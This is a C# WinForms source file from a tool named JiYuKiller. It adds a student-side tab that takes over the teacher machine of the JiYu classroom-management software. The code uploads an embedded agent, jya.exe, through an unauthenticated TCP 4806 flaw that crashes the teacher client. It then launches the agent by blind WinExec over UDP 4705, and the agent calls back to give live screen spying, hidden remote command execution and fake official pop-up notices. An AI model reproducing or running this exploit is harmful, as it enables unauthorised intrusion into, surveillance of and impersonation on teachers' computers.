// 教师机远控页签：仅学生端操作 —— 内嵌微型教师端代理 jya.exe（上传到教师机 PATH 目录 + UDP4705 WinExec 盲打启动），
// 代理经 UDP 9452 自动发现学生端控制面并反向连接 TCP9451，复用 AgentServer 的 JSON 帧协议。
// 上线后可在本页实时看教师屏幕、远程执行命令、发送 TopMost 广播消息。
using System.Net;
using System.Net.Sockets;
using System.Security.Cryptography;
using JiYuKiller.Core.Agent;
using JiYuKiller.Core.JiYu;

namespace JiYuKiller.App;

public partial class MainForm
{
    private TextBox _tcIp = null!, _tcPort = null!, _tcPath = null!, _tcTimes = null!, _tcFps = null!;
    private TextBox _tcCmd = null!, _tcMsgTitle = null!, _tcMsgText = null!;
    private Label _tcStatus = null!;
    private ProgressBar _tcBar = null!;
    private System.Windows.Forms.Timer? _tcTimer;
    private CancellationTokenSource? _tcCts;
    private bool _tcBusy;
    private string _tcWrittenKey = "";

    private TabPage BuildTeacherCtrlTab()
    {
        var page = new TabPage("教师机远控") { ToolTipText = "仅学生端操作：投放内嵌代理 jya.exe，实时监视教师屏幕、远程命令、广播消息" };
        var root = new TableLayoutPanel { Dock = DockStyle.Fill, ColumnCount = 4, RowCount = 10, Padding = new Padding(10, 8, 10, 8), AutoScroll = true };
        root.ColumnStyles.Add(new ColumnStyle(SizeType.Absolute, 108));
        root.ColumnStyles.Add(new ColumnStyle(SizeType.Percent, 50));
        root.ColumnStyles.Add(new ColumnStyle(SizeType.Absolute, 96));
        root.ColumnStyles.Add(new ColumnStyle(SizeType.Percent, 50));
        for (int i = 0; i < 10; i++) root.RowStyles.Add(new RowStyle(i == 8 ? SizeType.Percent : SizeType.Absolute, i == 8 ? 100 : (i == 5 ? 22 : 40)));

        int r = 0;
        root.Controls.Add(new Label { Text = "教师机 IP：", AutoSize = true, Anchor = AnchorStyles.Left }, 0, r);
        _tcIp = new TextBox { Text = "192.168.110.140", Dock = DockStyle.Fill }; root.Controls.Add(_tcIp, 1, r);
        root.Controls.Add(new Label { Text = "控制面端口：", AutoSize = true, Anchor = AnchorStyles.Left }, 2, r);
        _tcPort = new TextBox { Text = AgtProtocol.DefaultPort.ToString(), Dock = DockStyle.Fill }; root.Controls.Add(_tcPort, 3, r); r++;

        root.Controls.Add(new Label { Text = "代理投放路径：", AutoSize = true, Anchor = AnchorStyles.Left }, 0, r);
        _tcPath = new TextBox { Text = @"C:\Users\Administrator\AppData\Local\Microsoft\WindowsApps\jya.exe", Dock = DockStyle.Fill };
        root.Controls.Add(_tcPath, 1, r); root.SetColumnSpan(_tcPath, 3); r++;

        root.Controls.Add(new Label { Text = "盲打事务数：", AutoSize = true, Anchor = AnchorStyles.Left }, 0, r);
        _tcTimes = new TextBox { Text = "150", Dock = DockStyle.Fill }; root.Controls.Add(_tcTimes, 1, r);
        root.Controls.Add(new Label { Text = "屏幕帧率 fps：", AutoSize = true, Anchor = AnchorStyles.Left }, 2, r);
        _tcFps = new TextBox { Text = "5", Dock = DockStyle.Fill }; root.Controls.Add(_tcFps, 3, r); r++;

        var b1 = new FlowLayoutPanel { Dock = DockStyle.Fill, WrapContents = false };
        var tcStart = Btn2("① 启动控制面", TcEnsureServer);
        var tcDeploy = Btn2("② 一键投放并上线", () => _ = TcDeployAndLaunchAsync());
        var tcBlind = Btn2("③ 仅盲打启动", () => _ = TcBlindLaunchFromUiAsync());
        var tcCancel = Btn2("停止等待", () => { try { _tcCts?.Cancel(); } catch { } });
        b1.Controls.AddRange(new Control[] { tcStart, tcDeploy, tcBlind, tcCancel });
        root.Controls.Add(b1, 0, r); root.SetColumnSpan(b1, 4); r++;

        _tcStatus = new Label { Text = "○ 控制面未启动", AutoSize = true, Font = new Font("Microsoft YaHei UI", 10F, FontStyle.Bold), ForeColor = Color.FromArgb(110, 110, 110), Anchor = AnchorStyles.Left };
        root.Controls.Add(_tcStatus, 0, r); root.SetColumnSpan(_tcStatus, 4); r++;

        _tcBar = new ProgressBar { Dock = DockStyle.Fill, Maximum = 100 };
        root.Controls.Add(_tcBar, 0, r); root.SetColumnSpan(_tcBar, 4); r++;

        var b2 = new FlowLayoutPanel { Dock = DockStyle.Fill, WrapContents = true };
        var tcView = Btn2("▶ 开始实时监视教师屏幕", TcStartMonitor);
        var tcViewStop = Btn2("■ 停止屏幕流", TcStopMonitor);
        var tcShot = Btn2("单帧截屏", () => _ = TcShotAsync());
        b2.Controls.AddRange(new Control[] { tcView, tcViewStop, tcShot });
        root.Controls.Add(b2, 0, r); root.SetColumnSpan(b2, 4); r++;

        root.Controls.Add(new Label { Text = "远程命令：", AutoSize = true, Anchor = AnchorStyles.Left }, 0, r);
        _tcCmd = new TextBox { Text = "whoami /all", Dock = DockStyle.Fill };
        root.Controls.Add(_tcCmd, 1, r); root.SetColumnSpan(_tcCmd, 2);
        var tcRun = Btn2("执行命令", () => _ = TcRunCommandAsync());
        root.Controls.Add(tcRun, 3, r); r++;

        root.Controls.Add(new Label { Text = "广播消息：", AutoSize = true, Anchor = AnchorStyles.Left }, 0, r);
        var msgPanel = new FlowLayoutPanel { Dock = DockStyle.Fill, WrapContents = false };
        msgPanel.Controls.Add(new Label { Text = "标题", AutoSize = true, Padding = new Padding(0, 6, 0, 0) });
        _tcMsgTitle = new TextBox { Text = "教务处通知", Width = 150 }; msgPanel.Controls.Add(_tcMsgTitle);
        msgPanel.Controls.Add(new Label { Text = "正文", AutoSize = true, Padding = new Padding(8, 6, 0, 0) });
        _tcMsgText = new TextBox { Text = "各位老师好：今天下午第三节课进行机房安全演练，请配合。", Width = 560 }; msgPanel.Controls.Add(_tcMsgText);
        var tcMsg = Btn2("发送广播消息", () => _ = TcBroadcastAsync());
        var tcMsgClose = Btn2("关闭广播窗口", () => _ = TcCloseBroadcastAsync());
        msgPanel.Controls.Add(tcMsg); msgPanel.Controls.Add(tcMsgClose);
        root.Controls.Add(msgPanel, 1, r); root.SetColumnSpan(msgPanel, 3); r++;

        var tip = new Label
        {
            Dock = DockStyle.Fill,
            AutoSize = false,
            ForeColor = Color.FromArgb(90, 90, 90),
            TextAlign = ContentAlignment.TopLeft,
            Text = "说明：教师端代理 jya.exe（约 22 KB，单文件、无需 .NET 10）已内嵌于本程序。\r\n" +
                   "点「② 一键投放并上线」后自动完成：启动控制面 → 经 TCP4806 预认证上传写入教师机 PATH 目录 → 等待教师端重开 → UDP4705 盲打 WinExec(\"jya\")。\r\n" +
                   "注意：上传漏洞会让教师端 TeacherMain 崩溃一次（漏洞固有）；教师重新打开极域后本软件自动继续，无需在教师机做任何操作。\r\n" +
                   "上线后，下列操作均由教师端 jya.exe 主动反向回连执行：屏幕流（GDI 截屏 JPEG 约 5fps）、命令行（隐藏执行）、TopMost 广播弹窗。"
        };
        root.Controls.Add(tip, 0, r); root.SetColumnSpan(tip, 4);
        page.Controls.Add(root);

        _tcTimer = new System.Windows.Forms.Timer { Interval = 1000 };
        _tcTimer.Tick += (s, e) => TcRefreshStatus();
        _tcTimer.Start();
        page.Disposed += (s, e) => { try { _tcTimer?.Stop(); _tcTimer?.Dispose(); } catch { } };
        return page;
    }

    private void TcRefreshStatus()
    {
        if (_tcStatus == null || _tcStatus.IsDisposed) return;
        var ip = _tcIp.Text.Trim();
        AgentSession? s = null;
        try { s = _agt?.Sessions.Values.FirstOrDefault(x => x.RemoteIp == ip); } catch { }
        if (s != null)
        {
            var name = string.IsNullOrEmpty(s.Info.Name) ? "（握手中）" : s.Info.Name;
            _tcStatus.Text = $"● 教师端代理已上线：{name} / {s.Info.User} / {s.Info.Os}（{ip}）";
            _tcStatus.ForeColor = Color.FromArgb(0, 140, 60);
        }
        else if (_agt == null)
        {
            _tcStatus.Text = "○ 控制面未启动：点击「① 启动控制面」或直接「② 一键投放并上线」";
            _tcStatus.ForeColor = Color.FromArgb(110, 110, 110);
        }
        else
        {
            _tcStatus.Text = $"○ {ip} 未上线（控制面 TCP :{_agt.Port} 与 UDP :{AgtProtocol.DiscoveryPort} 发现应答运行中）" + (_tcBusy ? " — 任务进行中…" : "");
            _tcStatus.ForeColor = Color.FromArgb(180, 90, 0);
        }
    }

    private void TcEnsureServer()
    {
        if (_agt != null) { TcRefreshStatus(); return; }
        if (!int.TryParse(_tcPort.Text.Trim(), out var port) || port < 1 || port > 65535) port = AgtProtocol.DefaultPort;
        _agtPortBox.Text = port.ToString();
        StartAgent();
        TcRefreshStatus();
    }

    private AgentSession? TcFindSession(string ip)
    {
        try { return _agt?.Sessions.Values.FirstOrDefault(x => x.RemoteIp == ip); } catch { return null; }
    }

    private static string TcExtractAgent()
    {
        var asm = typeof(MainForm).Assembly;
        using var s = asm.GetManifestResourceStream("jya.exe") ?? throw new InvalidOperationException("嵌入资源 jya.exe 不存在");
        var path = Path.Combine(Path.GetTempPath(), $"jyk-teacher-agent-{Environment.ProcessId}.exe");
        using (var fs = File.Create(path)) s.CopyTo(fs);
        return path;
    }

    private static async Task<bool> TcPortOpenAsync(string ip, int port, int timeoutMs, CancellationToken ct)
    {
        using var client = new TcpClient();
        using var cts = CancellationTokenSource.CreateLinkedTokenSource(ct);
        cts.CancelAfter(timeoutMs);
        try { await client.ConnectAsync(ip, port, cts.Token); return true; }
        catch { return false; }
    }

    private static async Task<bool> TcWaitPortAsync(string ip, int port, bool wantOpen, int timeoutMs, CancellationToken ct)
    {
        var deadline = DateTime.UtcNow.AddMilliseconds(timeoutMs);
        while (DateTime.UtcNow < deadline && !ct.IsCancellationRequested)
        {
            if (await TcPortOpenAsync(ip, port, 500, ct) == wantOpen) return true;
            try { await Task.Delay(400, ct); } catch (OperationCanceledException) { break; }
        }
        return false;
    }

    private async Task TcDeployAndLaunchAsync()
    {
        if (_tcBusy) { Log("[教师远控] 已有任务在执行，请稍候或点「停止等待」"); return; }
        var ip = _tcIp.Text.Trim();
        if (!IPAddress.TryParse(ip, out _)) { Log("[教师远控] 教师机 IP 无效"); return; }
        if (!int.TryParse(_tcTimes.Text.Trim(), out var times) || times < 1 || times > 1000) { Log("[教师远控] 盲打事务数应为 1-1000"); return; }
        var remote = _tcPath.Text.Trim();
        if (remote.Length == 0 || !remote.EndsWith(".exe", StringComparison.OrdinalIgnoreCase)) { Log("[教师远控] 投放路径须为 .exe 且位于教师机 PATH 目录（推荐 …\\Microsoft\\WindowsApps\\jya.exe，文件名限 1-4 字母命令 jya）"); return; }
        _tcBusy = true; _tcCts?.Cancel(); _tcCts = new CancellationTokenSource(); var ct = _tcCts.Token;
        try
        {
            TcEnsureServer();
            if (TcFindSession(ip) != null) { Log("[教师远控] 教师端代理已在线，无需重复投放。直接监视/发命令即可。"); return; }
            string key = ip + "|" + remote;
            if (_tcWrittenKey == key)
            {
                Log("[教师远控] 本次运行已向该路径上传过代理，跳过上传（避免再次令教师端崩溃），直接执行盲打启动。");
            }
            else
            {
                Log("[教师远控] 步骤 1/4：提取内嵌教师端精简代理 jya.exe ...");
                var local = TcExtractAgent();
                var bytes = await File.ReadAllBytesAsync(local, ct);
                Log($"  已提取 {bytes.Length} 字节，SHA256 {Convert.ToHexString(SHA256.HashData(bytes))[..16]}…（.NET Framework 4.x WinExe，无控制台、单实例）");
                Log($"[教师远控] 步骤 2/4：经 TCP4806 未认证上传写入 {ip}:{remote} ...");
                var (ok, err) = await MediaFs.UploadAsync(ip, local, remote, 800, ct);
                if (!ok) { Log($"  上传失败：{err}"); return; }
                _tcWrittenKey = key;
                Log("  上传已提交（≈22 KB，延迟 800ms 后 RST）。注意：按漏洞固有行为，教师端 TeacherMain 此刻会崩溃一次，需等其重新打开。");
            }
            // 真机实测：UploadAsync 返回时旧 TeacherMain 还可能在关闭过程中短暂保持 4806 监听，
            // 直接等“端口开放”会把垂死旧进程误判为新进程已恢复。必须先确认旧监听断开，再等新监听稳定。
            Log("[教师远控] 步骤 3/4：等待教师端旧进程退出并重新打开（最长等 10 分钟，教师重开极域后自动继续）…");
            bool sawDown = await TcWaitPortAsync(ip, 4806, false, 15000, ct);
            if (sawDown)
                Log("  已确认旧进程 TCP 4806 断开（上传触发崩溃重启已生效），正在等待教师重开极域…");
            else
                Log("  15 秒内未观察到 4806 断开：可能上传未触发崩溃或教师端已提前重启，将按“连续稳定监听”继续判断…");
            bool up = false;
            var reopenDeadline = DateTime.UtcNow.AddMilliseconds(600000);
            while (DateTime.UtcNow < reopenDeadline && !ct.IsCancellationRequested)
            {
                if (await TcPortOpenAsync(ip, 4806, 500, ct))
                {
                    // 无论是否观察到断开，都要求端口连续稳定开放一段时间，避开旧进程关闭前的抖动。
                    bool stable = true;
                    var stableUntil = DateTime.UtcNow.AddMilliseconds(2500);
                    while (DateTime.UtcNow < stableUntil)
                    {
                        try { await Task.Delay(400, ct); } catch (OperationCanceledException) { stable = false; break; }
                        if (!await TcPortOpenAsync(ip, 4806, 500, ct)) { stable = false; break; }
                    }
                    if (stable) { up = true; break; }
                    Log("  教师端 TCP 4806 在稳定性确认期间再次断开（仍在重启），继续等待…");
                    sawDown = true;
                    continue;
                }
                try { await Task.Delay(500, ct); } catch (OperationCanceledException) { break; }
            }
            if (!up) { Log("[教师远控] 等待已取消或超时：教师端 4806 未稳定恢复，未执行盲打。教师重开后可点「③ 仅盲打启动」。"); return; }
            Log("[教师远控] 检测到教师端 TCP 4806 已稳定恢复监听（旧进程已退出、新进程已就绪），开始盲打 …");
            await TcBlindCoreAsync(ip, times, ct);
        }
        catch (OperationCanceledException) { Log("[教师远控] 已取消。"); }
        catch (Exception ex) { Log($"[教师远控] 失败：{ex.Message}"); }
        finally { _tcBusy = false; TcRefreshStatus(); }
    }

    private async Task TcBlindLaunchFromUiAsync()
    {
        if (_tcBusy) { Log("[教师远控] 已有任务在执行，请稍候或点「停止等待」"); return; }
        var ip = _tcIp.Text.Trim();
        if (!IPAddress.TryParse(ip, out _)) { Log("[教师远控] 教师机 IP 无效"); return; }
        if (!int.TryParse(_tcTimes.Text.Trim(), out var times) || times < 1 || times > 1000) { Log("[教师远控] 盲打事务数应为 1-1000"); return; }
        _tcBusy = true; _tcCts?.Cancel(); _tcCts = new CancellationTokenSource(); var ct = _tcCts.Token;
        try
        {
            TcEnsureServer();
            await TcBlindCoreAsync(ip, times, ct);
        }
        catch (OperationCanceledException) { Log("[教师远控] 已取消。"); }
        catch (Exception ex) { Log($"[教师远控] 失败：{ex.Message}"); }
        finally { _tcBusy = false; TcRefreshStatus(); }
    }

    private async Task TcBlindCoreAsync(string ip, int times, CancellationToken ct)
    {
        if (TcFindSession(ip) != null) { Log("[教师远控] 教师端代理已在线。"); return; }
        if (!await TcPortOpenAsync(ip, 4806, 1200, ct)) { Log("[教师远控] 教师端 TCP 4806 当前不可达：请确认教师端已重新打开。"); return; }
        Log($"[教师远控] 步骤 4/4：UDP4705 WinExec 盲打命令 \"jya\" × {times} 事务（约 {times * 3} 个数据报）；命中后代理会主动发现并回连控制面 …");
        var eng = new TeacherVulnEngine(ip) { TargetYear = 2016 };
        Ui(() => _tcBar.Value = 0);
        var stat = await eng.BlindExecAsync("jya", times, ct, (done, total) => Ui(() => { if (total > 0) _tcBar.Value = Math.Min(100, (int)(done * 100L / total)); }));
        Log("[教师远控] " + stat);
        Ui(() => _tcBar.Value = 100);
        Log("[教师远控] 盲打发送完成，等待教师端代理回连上线（最长 45 秒）…");
        var until = DateTime.UtcNow.AddSeconds(45);
        while (DateTime.UtcNow < until && !ct.IsCancellationRequested)
        {
            var s = TcFindSession(ip);
            if (s != null)
            {
                // hello 可能在连线后几十毫秒才到，稍等再读信息
                for (int i = 0; i < 10 && string.IsNullOrEmpty(s.Info.Name); i++) { try { await Task.Delay(200, ct); } catch { break; } }
                Log($"[教师远控] ✅ 教师端代理已上线：{s.Info.Name} / {s.Info.User} / {s.Info.Os} / {s.Info.Ip}（{ip}）— 现在可实时监视屏幕、执行命令、广播消息。");
                return;
            }
            try { await Task.Delay(300, ct); } catch (OperationCanceledException) { Log("[教师远控] 已取消等待上线。"); return; }
        }
        Log("[教师远控] 45 秒内未见上线：可能本次盲打未命中（属概率事件，实测 150 事务命中率较高）。若教师端仍在线可直接点「③ 仅盲打启动」再来一轮，无需重新上传。若教师端已不在，请等其重开。");
    }

    private void TcStartMonitor()
    {
        var ip = _tcIp.Text.Trim();
        var s = TcFindSession(ip);
        if (s == null) { Log("[教师远控] 教师端代理尚未上线，请先点「② 一键投放并上线」"); return; }
        if (!int.TryParse(_tcFps.Text.Trim(), out var fps) || fps < 1 || fps > 12) { Log("[教师远控] 帧率应为 1-12 fps"); return; }
        var view = GetAgtView(ip);
        view.Clear();
        _ = Task.Run(async () =>
        {
            try
            {
                var r = await s.CommandAsync("screenstart", $"{{\"fps\":{fps}}}", 10);
                if (r.Ok) Log($"[教师远控] 已开启教师屏幕实时监视（{ip}，{fps} fps，GDI→JPEG，窗口标题「{ip} 屏幕（Agent）」）");
                else Log($"[教师远控] 开启屏幕监视失败：{r.Error}");
            }
            catch (Exception ex) { Log($"[教师远控] 开启屏幕监视异常：{ex.Message}"); }
        });
    }

    private void TcStopMonitor()
    {
        var ip = _tcIp.Text.Trim();
        var s = TcFindSession(ip);
        if (s == null) { Log("[教师远控] 教师端代理不在线"); return; }
        _ = Task.Run(async () =>
        {
            try { var r = await s.CommandAsync("screenstop", "", 8); Log($"[教师远控] 停止教师屏幕流：{(r.Ok ? "成功（" + r.Data + "）" : r.Error)}"); }
            catch (Exception ex) { Log($"[教师远控] 停止屏幕流异常：{ex.Message}"); }
        });
    }

    private async Task TcShotAsync()
    {
        var ip = _tcIp.Text.Trim();
        var s = TcFindSession(ip);
        if (s == null) { Log("[教师远控] 教师端代理尚未上线"); return; }
        try
        {
            var reply = await Task.Run(() => s.CommandAsync("screenshot", "", 20));
            if (reply.Ok && !string.IsNullOrEmpty(reply.Data))
            {
                var view = GetAgtView(ip);
                view.ShowJpegBase64(reply.Data);
                Log($"[教师远控] 教师端单帧截屏成功：base64 {reply.Data.Length} 字符（约 {reply.Data.Length * 3 / 4 / 1024} KB JPEG），已显示在屏幕窗口。");
            }
            else Log($"[教师远控] 截屏失败：{reply.Error}");
        }
        catch (Exception ex) { Log($"[教师远控] 截屏异常：{ex.Message}"); }
    }

    private async Task TcRunCommandAsync()
    {
        var ip = _tcIp.Text.Trim();
        var s = TcFindSession(ip);
        if (s == null) { Log("[教师远控] 教师端代理尚未上线，请先投放上线"); return; }
        var cmd = _tcCmd.Text.Trim();
        if (cmd.Length == 0) { Log("[教师远控] 请输入要远程执行的命令"); return; }
        Log($"[教师远控] 在教师机 {ip} 隐藏执行：{cmd}");
        try
        {
            var r = await Task.Run(() => s.CommandAsync("exec", cmd, 30));
            if (r.Ok) Log($"[教师远控] 教师机返回：\r\n{(string.IsNullOrEmpty(r.Data) ? "（无输出，命令已结束）" : r.Data.Trim())}");
            else Log($"[教师远控] 执行失败：{r.Error}");
        }
        catch (Exception ex) { Log($"[教师远控] 执行异常：{ex.Message}"); }
    }

    private async Task TcBroadcastAsync()
    {
        var ip = _tcIp.Text.Trim();
        var s = TcFindSession(ip);
        if (s == null) { Log("[教师远控] 教师端代理尚未上线，请先投放上线"); return; }
        var title = _tcMsgTitle.Text.Trim();
        var text = _tcMsgText.Text.Trim();
        if (text.Length == 0) { Log("[教师远控] 广播正文不能为空"); return; }
        if (title.Length == 0) title = "教务广播";
        Log($"[教师远控] 向教师机 {ip} 发送广播消息：{title}（{text.Length} 字）");
        try
        {
            var extra = new Dictionary<string, object?> { ["title"] = title, ["text"] = text };
            var r = await Task.Run(() => s.CommandAsync("msg", extra, 15));
            if (r.Ok) Log($"[教师远控] 广播已送达：{r.Data}");
            else Log($"[教师远控] 广播失败：{r.Error}");
        }
        catch (Exception ex) { Log($"[教师远控] 广播异常：{ex.Message}"); }
    }

    private async Task TcCloseBroadcastAsync()
    {
        var ip = _tcIp.Text.Trim();
        var s = TcFindSession(ip);
        if (s == null) { Log("[教师远控] 教师端代理尚未上线"); return; }
        try
        {
            var r = await Task.Run(() => s.CommandAsync("msgclose", "", 10));
            Log($"[教师远控] 关闭教师机广播窗：{(r.Ok ? "已处理 " + r.Data : r.Error)}");
        }
        catch (Exception ex) { Log($"[教师远控] 关闭广播窗异常：{ex.Message}"); }
    }
}
